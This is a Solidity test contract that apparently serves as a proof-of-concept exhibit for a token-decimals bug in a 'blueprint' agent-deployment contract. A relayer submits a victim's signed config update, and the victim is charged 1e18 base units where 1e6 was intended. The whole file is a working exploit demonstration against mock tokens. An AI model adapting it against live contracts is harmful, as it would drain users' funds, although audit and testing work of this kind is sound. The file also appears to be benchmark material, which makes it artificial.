// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9113_L04_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant RELAYER_PK = 0xB0B;
    string constant BASE64_PROPOSAL = "proposal";
    string constant SERVER_URL = "app.crestal.network";
    string constant UPDATED_CONFIG = "updatedConfig";

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address relayer = vm.addr(RELAYER_PK);

        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);

        // Owner configures mockToken as payment token and sets update cost to 1e18 (intended 1 USDC under 18-dec assumption)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1e18);

        // Victim gets tokens and approves blueprint
        mockToken.mint(victim, 10e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 10e18);

        // Victim creates a deployment request (cost 0) so requestID exists with status Pickup and owner victim
        bytes32 pid = keccak256("project1");
        vm.prank(victim);
        bytes32 reqID = blueprint.createAgentWithToken(pid, BASE64_PROPOSAL, workerAddress, SERVER_URL, address(mockToken));

        // Victim signs the update config digest
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, UPDATED_CONFIG, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = mockToken.balanceOf(victim);

        // Relayer submits the signed update
        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqID, UPDATED_CONFIG, sig);

        uint256 balAfter = mockToken.balanceOf(victim);
        // Overcharge: victim paid 1e18 base units instead of intended 1e6 (1 USDC with 6 decimals)
        assertEq(balBefore - balAfter, 1e18, "victim should be overcharged 1e18 base units");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 1e18, "fee wallet should receive 1e18");
    }
}
